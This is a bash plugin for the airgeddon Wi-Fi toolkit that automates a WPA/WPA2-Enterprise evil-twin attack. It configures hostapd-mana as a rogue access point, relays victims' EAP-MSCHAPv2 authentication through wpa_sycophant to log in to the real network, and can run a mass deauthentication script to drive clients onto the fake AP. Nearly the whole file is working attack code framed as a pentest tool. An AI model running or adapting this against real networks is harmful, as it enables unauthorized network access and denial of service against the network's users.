#!/usr/bin/env bash

#Global shellcheck disabled warnings
#shellcheck disable=SC2034,SC2154
plugin_name="wpe_relay"
plugin_description="Plugin for automating the process of WPA/WPA2-Enterprise AP Evil Twin + EAP (MSCHAPv2) Relay "
plugin_author="Mefistolka"

#Enabled 1 / Disabled 0 - Set this plugin as enabled - Default value 1
plugin_enabled=1

###### PLUGIN REQUIREMENTS ######

#Set airgeddon versions to apply this plugin (leave blank to set no limits, minimum version recommended is 10.0 on which plugins feature was added)
plugin_minimum_ag_affected_version="11.61"
plugin_maximum_ag_affected_version=""

#Set only one element in the array "*" to affect all distros, otherwise add them one by one with the name which airgeddon uses for that distro (examples "BlackArch", "Parrot", "Kali")
plugin_distros_supported=("Kali")

######################## PLUGIN BEGAN #####################################
interface_for_hostapd_mana="wlan0"
interface_for_hostapd_mana_bssid="62:27:e2:b0:8b:cf"
eap_user_file="ag.hostapd.eap_user"

interface_for_wpa_sycophant="wlan1"
wpa_sycophant_file="ag.wpa_sycophant.conf"
wpa_sycophant_log="ag.wpa_sycophant.log"


interface_for_mass_deauth="wlan2"
mass_deauth_log="ag.mass_deauth.log"

function check_prerequirements() {

	debug_print

	base_path="${scriptfolder}${plugins_dir}"
	[ -e "${base_path}wpa_sycophant" ] || return False
	[ -e "${base_path}wpa_sycophant/wpa_supplicant/wpa_supplicant" ] || return False
	[ -e "${base_path}mass_deauth.py" ] || return False
}

function check_ip_for_interface() {

	debug_print

	return $(ip addr show $1 | grep "inet " | awk '{print $2}')
}



function set_hostapd_mana_config_for_relay() {

	debug_print

	rm -rf "${tmpdir}${hostapd_mana_file}" > /dev/null 2>&1
	rm -rf "${tmpdir}${hostapd_mana_out}" > /dev/null 2>&1

	{
	echo -e "interface=${interface_for_hostapd_mana}"
	echo -e "ssid=${essid}"
	echo -e "mana_wpaout=${tmpdir}${hostapd_mana_out}"
	echo -e "channel=${channel}"
	echo -e "bssid=${interface_for_hostapd_mana_bssid}"
	} >> "${tmpdir}${hostapd_mana_file}"

	if [ "${channel}" -gt 14 ]; then
		{
		echo -e "hw_mode=a"
		} >> "${tmpdir}${hostapd_mana_file}"
	else
		{
		echo -e "hw_mode=g"
		} >> "${tmpdir}${hostapd_mana_file}"
	fi

	{
	echo -e "# EAP network"
	echo -e "wpa=3"
	echo -e "wpa_key_mgmt=WPA-EAP"
	echo -e "wpa_pairwise=TKIP CCMP"
	echo -e "auth_algs=3"
	echo -e ""
	echo -e "ieee8021x=1"
	echo -e "eapol_key_index_workaround=0"
	echo -e "eap_server=1"
	echo -e "eap_user_file=${tmpdir}${eap_user_file}"
	echo -e "ca_cert=/etc/hostapd-mana/certs/ca.pem"
	echo -e "server_cert=/etc/hostapd-mana/certs/server.pem"
	echo -e "private_key=/etc/hostapd-mana/certs/server.key"
	echo -e "private_key_passwd="
	echo -e "dh_file=/etc/hostapd-mana/certs/dhparam.pem"
	echo -e "mana_wpe=1"
	echo -e "mana_eapsuccess=1"
	echo -e ""
	echo -e "# enable sycophant and configure"
	echo -e "enable_sycophant=1"
	echo -e "sycophant_dir=/tmp/"
	} >> "${tmpdir}${hostapd_mana_file}"

}

function set_eap_user_file_for_relay() {

	debug_print

	rm -rf "${tmpdir}${eap_user_file}" > /dev/null 2>&1

	{
	echo -e "*     PEAP,TTLS,TLS,MD5,GTC"
 	echo -e '"t"   TTLS-MSCHAPV2,MSCHAPV2,MD5,GTC,TTLS-PAP,TTLS-CHAP,TTLS-MSCHAP    "1234test" [2]'
	} >> "${tmpdir}${eap_user_file}"

}

function set_wpa_sycophant_config_for_relay() {

	debug_print

	rm -rf "${tmpdir}${wpa_sycophant_file}" > /dev/null 2>&1

	{
	echo -e "network={"
	echo -e "  ssid=\"${essid}\""
	echo -e "  # The SSID you would like to relay and authenticate against. "
	echo -e "  scan_ssid=1"
	echo -e "  key_mgmt=WPA-EAP"
	echo -e "  # Do not modify"
	echo -e "  identity=\"\""
	echo -e "  anonymous_identity=\"\""
	echo -e "  password=\"\""
	echo -e "  # This initialises the variables for me."
	echo -e "  # -------------"
	echo -e "  eap=PEAP"
	echo -e "  phase1=\"crypto_binding=0 peaplabel=0\""
	echo -e "  phase2=\"auth=MSCHAPV2\""
	echo -e "  # Dont want to connect back to ourselves,"
	echo -e "  # so add your rogue BSSID here."
	echo -e "  bssid_blacklist=${interface_for_hostapd_mana_bssid}"
	echo -e "}"
	} >> "${tmpdir}${wpa_sycophant_file}"

}



function start_rouge_ap_with_hostapd_mana() {

	debug_print

	if "${AIRGEDDON_FORCE_NETWORK_MANAGER_KILLING:-true}"; then
		${airmon} check kill > /dev/null 2>&1
		nm_processes_killed=1
	else
		if [ "${check_kill_needed}" -eq 1 ]; then
			${airmon} check kill > /dev/null 2>&1
			nm_processes_killed=1
		fi
	fi

	rm -rf "${tmpdir}${hostapd_mana_log}" > /dev/null 2>&1
	recalculate_windows_sizes
	manage_output "+j -bg \"#000000\" -fg \"#00FF00\" -geometry ${g1_topright_window} -T \"AP\"" "hostapd-mana \"${tmpdir}${hostapd_mana_file}\" 2>&1 | tee ${tmpdir}${hostapd_mana_log}" "AP"
	
	if [ "${AIRGEDDON_WINDOWS_HANDLING}" = "xterm" ]; then
		hostapd_mana_pid=$!
	fi

	sleep 3s
}

function start_relay_with_wpa_sycophant() {

	debug_print

	rm -rf "${tmpdir}${wpa_sycophant_log}" > /dev/null 2>&1

	recalculate_windows_sizes
	manage_output "+j -bg \"#000000\" -fg \"#00FF00\" -geometry ${g1_topleft_window} -T \"wpa_sycophant\"" "cd \"${scriptfolder}${plugins_dir}wpa_sycophant\" && ./wpa_sycophant.sh -c \"${tmpdir}${wpa_sycophant_file}\" -i ${interface_for_wpa_sycophant} 2>&1 | tee ${tmpdir}${wpa_sycophant_log}" "wpa_sycopath" "active"
	if [ "${AIRGEDDON_WINDOWS_HANDLING}" = "xterm" ]; then
		wpa_sycophant_pid=$!
	fi

	sleep 3s
}

function  start_mass_deauth_attack() {

	debug_print
	python3=python3

	recalculate_windows_sizes
	manage_output "+j -bg \"#000000\" -fg \"#FFC0CB\" -geometry ${g1_bottomright_window} -T \"mass deauth attack\"" "${python3} ${scriptfolder}${plugins_dir}mass_deauth.py ${interface_for_mass_deauth} ${tmpdir}nws.txt ${essid} 2>&1" "mass deauth attack"
	if [ "${AIRGEDDON_WINDOWS_HANDLING}" = "xterm" ]; then
		mass_deauth_pid=$!
	fi

	sleep 3s
}

function kill_processes() {

	debug_print

	kill_pid_and_children_recursive  "${hostapd_mana_pid}" &> /dev/null
	kill_pid_and_children_recursive  "${wpa_sycophant_pid}" &> /dev/null
	if [[ $1 == "with_deauth" ]]; then
		kill_pid_and_children_recursive "${mass_deauth_pid}" &> /dev/null
	fi

	if [ "${AIRGEDDON_WINDOWS_HANDLING}" = "tmux" ]; then
		kill_tmux_windows
	fi
}



function check_wpa_sycophant_log_for_connection() {

	debug_print

	while true; do
		if grep -Eqim1 '^EAP-MSCHAPV2: Authentication succeeded' "${tmpdir}${wpa_sycophant_log}"; then
			kill_pid_and_children_recursive  "${mass_deauth_pid}" &> /dev/null
			kill_pid_and_children_recursive  "${hostapd_mana_pid}" &> /dev/null
			sleep 5s
			
			language_strings "${language}" checking_an_ip_address 
			if ! check_ip_for_interface ${interface_for_wpa_sycophant}; then
				language_strings "${language}" ip_not_set_use_dhclient 
				dhclient ${interface_for_wpa_sycophant}
				sleep 5s

				if ! check_ip_for_interface ${interface_for_wpa_sycophant}; then
					language_strings "${language}" ip_setting_failed_sad "red"
				else
					language_strings "${language}" ip_setting_successfull "green"
				fi
			else
				language_strings "${language}" ip_setting_successfull "green"
			fi

			yesno="n"
			while [ "${yesno}" != "y" ]; do
				ask_yesno do_you_want_to_exit_to_end_relay no
			done

			break
		fi

		if ! ps -p "${hostapd_mana_pid}" > /dev/null 2>&1; then
			language_strings "${language}" no_hostapd_mana_pid_end_attack "red"
			sleep 2s
			break
		fi

		if ! ps -p "${wpa_sycophant_pid}" > /dev/null 2>&1; then
			language_strings "${language}" no_wpa_sycophant_pid_end_attack "red"
			sleep 2s
			break
		fi

		sleep 3
	done
}



function select_interface_for_hostapd_mana() {
	while true; do
		language_strings "${language}" select_interface_for_hostapd_mana "green"
		read -rp "> " interface_for_hostapd_mana
		if [[ -z "$interface_for_hostapd_mana" ]]; then
			interface_for_hostapd_mana="wlan0"
		fi
		if check_interface_wifi ${interface_for_hostapd_mana}; then
			break
		fi
	done
}

function select_interface_for_wpa_sycophant() {
	while true; do
		language_strings "${language}" select_interface_for_wpa_sycophant "green"
		read -rp "> " interface_for_wpa_sycophant
		if [[ -z "$interface_for_wpa_sycophant" ]]; then
			interface_for_wpa_sycophant="wlan1"
		fi
		if check_interface_wifi ${interface_for_wpa_sycophant}; then
			break
		fi
	done
}

function select_interface_for_mass_deauth() {
	while true; do
		language_strings "${language}" select_interface_for_mass_deauth "green"
		read -rp "> " interface_for_mass_deauth
		if [[ -z "$interface_for_mass_deauth" ]]; then
			interface_for_mass_deauth="wlan2"
		fi
		if check_interface_wifi ${interface_for_mass_deauth}; then
			break
		fi
	done
}



function exec_wpe_relay_attack() {

	debug_print
	
	# Check for requierments and placement
	if ! check_prerequirements; then 
		get_the_message="no"
		language_strings "${language}" check_requierments "red"
		read -rp "> " get_the_message
		wpa_2_enterprise_relay_hookable_for_menus
	fi

	# Check if interface is in monitor mode
	if check_monitor_enabled "${interface}"; then
		echo
		language_strings "${language}" put_all_interfaces_in_managed_mode "red"
		language_strings "${language}" 115 "read"
		wpa_2_enterprise_relay_hookable_for_menus
	fi

	# Select interfaces for attack
	select_interface_for_hostapd_mana
	select_interface_for_wpa_sycophant
	if [[ $1 == "with_deauth" ]]; then
		select_interface_for_mass_deauth
	fi

	# Attack?
	ask_yesno do_you_want_to_start_attack "yes"
	if [ "${yesno}" = "n" ]; then
		return
	fi


	# Put interface_for_hostapd_mana and interface_for_wpa_sycophant to managed mode
	if check_monitor_enabled "${interface_for_hostapd_mana}"; then
		echo
		language_strings "${language}" put_interface_for_hostapd_mana_to_managed_mode "read"
		managed_option "${interface_for_hostapd_mana}"
	fi

	if check_monitor_enabled "${interface_for_wpa_sycophant}"; then
		echo
		language_strings "${language}" put_interface_for_wpa_sycophant_to_managed_mode "read"
		managed_option "${interface_for_wpa_sycophant}"
	fi

	set_eap_user_file_for_relay
	set_hostapd_mana_config_for_relay

	set_wpa_sycophant_config_for_relay
	
	# Start WPA Enterprise Relay attack
	start_rouge_ap_with_hostapd_mana
	start_relay_with_wpa_sycophant
	if [[ $1 == "with_deauth" ]]; then
		start_mass_deauth_attack
	fi

	check_wpa_sycophant_log_for_connection

	kill_processes $1
	sleep 5s

	wpa_2_enterprise_relay_hookable_for_menus
}


function wpa_2_enterprise_relay_hookable_for_menus() {

	debug_print

	if [[ -z ${bssid} ]] || [[ -z ${essid} ]] || [[ -z ${channel} ]] || [[ "${essid}" = "(Hidden Network)" ]]; then
		echo
		language_strings "${language}" 125 "yellow"
		language_strings "${language}" 115 "read"
		if ! explore_for_targets_option "WPA" "enterprise"; then
			return 1
		fi
	fi

	clear
	language_strings "${language}" wpe_relay_title "green"
	current_menu="enterprise_attacks_menu"
	initialize_menu_and_print_selections
	echo
	language_strings "${language}" 47 "green"
	print_simple_separator
	language_strings "${language}" 521
	language_strings "${language}" 48
	language_strings "${language}" 55
	language_strings "${language}" 56
	print_simple_separator
	language_strings "${language}" wpe_relay_attack
	language_strings "${language}" wpe_relay_attack_with_deauth
	read -rp "> " main_option
	case ${main_option} in
		0)
			return
		;;
		1)
			select_interface
		;;
		2)
			monitor_option "${interface}"
		;;
		3)
			managed_option "${interface}"
		;;
		4)
			exec_wpe_relay_attack
		;;
		5)
			exec_wpe_relay_attack "with_deauth"
		;;
		*)
			invalid_menu_option
		;;
	esac
	
	wpa_2_enterprise_relay_hookable_for_menus
}


function wpe_relay_override_enterprise_attacks_menu() {

	debug_print

	clear
	language_strings "${language}" 84 "title"
	current_menu="enterprise_attacks_menu"
	initialize_menu_and_print_selections
	echo
	language_strings "${language}" 47 "green"
	print_simple_separator
	language_strings "${language}" 59
	language_strings "${language}" 48
	language_strings "${language}" 55
	language_strings "${language}" 56
	language_strings "${language}" 49
	language_strings "${language}" 627 "separator"
	language_strings "${language}" 628 enterprise_certificates_dependencies[@]
	language_strings "${language}" 117 "separator"
	language_strings "${language}" 260 enterprise_attack_dependencies[@]
	language_strings "${language}" 248 "separator"
	language_strings "${language}" 307 enterprise_attack_dependencies[@]
	language_strings "${language}" 740 "separator"
	language_strings "${language}" 741 enterprise_identities_dependencies[@]
	language_strings "${language}" 748 enterprise_certificates_analysis_dependencies[@]
	language_strings "${language}" wpe_relay_for_separator "separator"
	language_strings "${language}" wpe_relay_wpa2_chose
	language_strings "${language}" wpe_relay_wpa3_chose

	print_hint

	read -rp "> " enterprise_option
	case ${enterprise_option} in
		0)
			return
		;;
		1)
			select_interface
		;;
		2)
			monitor_option "${interface}"
		;;
		3)
			managed_option "${interface}"
		;;
		4)
			explore_for_targets_option "WPA" "enterprise"
		;;
		5)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				custom_certificates_questions
				create_certificates_config_files
				create_custom_certificates
			fi
		;;
		6)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				current_iface_on_messages="${interface}"
				if check_interface_wifi "${interface}"; then
					if [ "${adapter_vif_support}" -eq 0 ]; then
						ask_yesno 696 "no"
						if [ "${yesno}" = "y" ]; then
							et_enterprise_attack_adapter_prerequisites_ok=1
						fi
					else
						et_enterprise_attack_adapter_prerequisites_ok=1
					fi

					if [ "${et_enterprise_attack_adapter_prerequisites_ok}" -eq 1 ]; then
						if custom_certificates_integration; then
							enterprise_mode="smooth"
							et_dos_menu "enterprise"
						fi
					fi
				else
					echo
					language_strings "${language}" 281 "red"
					language_strings "${language}" 115 "read"
				fi
			fi
		;;
		7)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				current_iface_on_messages="${interface}"
				if check_interface_wifi "${interface}"; then
					if [ "${adapter_vif_support}" -eq 0 ]; then
						ask_yesno 696 "no"
						if [ "${yesno}" = "y" ]; then
							et_enterprise_attack_adapter_prerequisites_ok=1
						fi
					else
						et_enterprise_attack_adapter_prerequisites_ok=1
					fi

					if [ "${et_enterprise_attack_adapter_prerequisites_ok}" -eq 1 ]; then
						if custom_certificates_integration; then
							enterprise_mode="noisy"
							et_dos_menu "enterprise"
						fi
					fi
				else
					echo
					language_strings "${language}" 281 "red"
					language_strings "${language}" 115 "read"
				fi
			fi
		;;
		8)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				enterprise_identities_and_certitifcates_analysis "identities"
			fi
		;;
		9)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				enterprise_identities_and_certitifcates_analysis "certificates"
			fi
		;;
		10)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				wpa_2_enterprise_relay_hookable_for_menus
			fi
		;;
		11)
			if contains_element "${enterprise_option}" "${forbidden_options[@]}"; then
				forbidden_menu_option
			else
				enterprise_attacks_menu
			fi
		;;
		*)
			invalid_menu_option
		;;
	esac

	enterprise_attacks_menu
}





function wpe_relay_prehook_hookable_for_languages() {

	# from function wpe_relay_override_enterprise_attacks_menu
	arr["ENGLISH","wpe_relay_for_separator"]="WPE Relay"
	arr["ENGLISH","wpe_relay_wpa2_chose"]="10.  WPA 2 Enterprise Relay"
	arr["ENGLISH","wpe_relay_wpa3_chose"]="11.  WPA 3 Enterprise Relay (WORK IN PROGRESS)"


	# from wpa_2_enterprise_relay_hookable_for_menus
	arr["ENGLISH","wpe_relay_title"]="*************************** WPE Relay attacks menu ****************************"
	arr["ENGLISH","wpe_relay_attack"]="4.  Attack without deauth"
	arr["ENGLISH","wpe_relay_attack_with_deauth"]="5.  Attack with mass deauth"
	

	# from function select_interface_for_hostapd_mana
	arr["ENGLISH","select_interface_for_hostapd_mana"]="Enter wlan, that will be used for rouge AP hostapd-mana (default: wlan0):"
	
	# from function select_interface_for_wpa_sycophant
	arr["ENGLISH","select_interface_for_wpa_sycophant"]="Enter wlan, that will be used for wpa_sycophant (default: wlan1):"
	
	# from function select_interface_for_mass_deauth
	arr["ENGLISH","select_interface_for_mass_deauth"]="Enter wlan, that will be used for mass deauth attack (default: wlan2):"
	
	# from function exec_wpe_relay_attack
    arr["ENGLISH","check_requierments"]="Please, make sure, that all requierments are installed and placed correctly: \nplugins\n├── mass_deauth.py\n├── wpa_sycophant\n│   ├── wpa_supplicant\n│   │   └── wpa_supplicant\n│   └── wpa_sycophant.sh\n└── wpe_relay.sh\n[Enter] to continue"
	arr["ENGLISH","put_all_interfaces_in_managed_mode"]="Please put all of your interfaces in managed mode before starting this attack"
	arr["ENGLISH","put_interface_for_hostapd_mana_to_managed_mode"]="Setting interface_for_hostapd_mana to managed mode..."
	arr["ENGLISH","put_interface_for_wpa_sycophant_to_managed_mode"]="Setting interface_for_wpa_sycophant to managed mode..."
	arr["ENGLISH","do_you_want_to_start_attack"]="Do you want to start an attack (default 'yes')? \${normal_color}\${visual_choice}"
	
	# from function check_wpa_sycophant_log_for_connection
	arr["ENGLISH","checking_an_ip_address"]="Checking an IP address on the \${interface_for_wpa_sycophant}..."
	arr["ENGLISH","ip_not_set_use_dhclient"]="IP is not set, trying to get IP with dhclient..."
	arr["ENGLISH","ip_setting_failed_sad"]="Setting is failed, now you on your own..."
	arr["ENGLISH","ip_setting_successfull"]="Successfully received an IP address! Do some pentest now."
	arr["ENGLISH","no_hostapd_mana_pid_end_attack"]="hostapd_mana process NOT found. Ending attack..."
	arr["ENGLISH","no_wpa_sycophant_pid_end_attack"]="wpa_sycophant process NOT found. Ending attack..."
	arr["ENGLISH","do_you_want_to_exit_to_end_relay"]="Relay successfull! Check IP address, if not use dhclient [interface].\n If you want to end relay and disconnect from AP enter 'yes'."
	
}
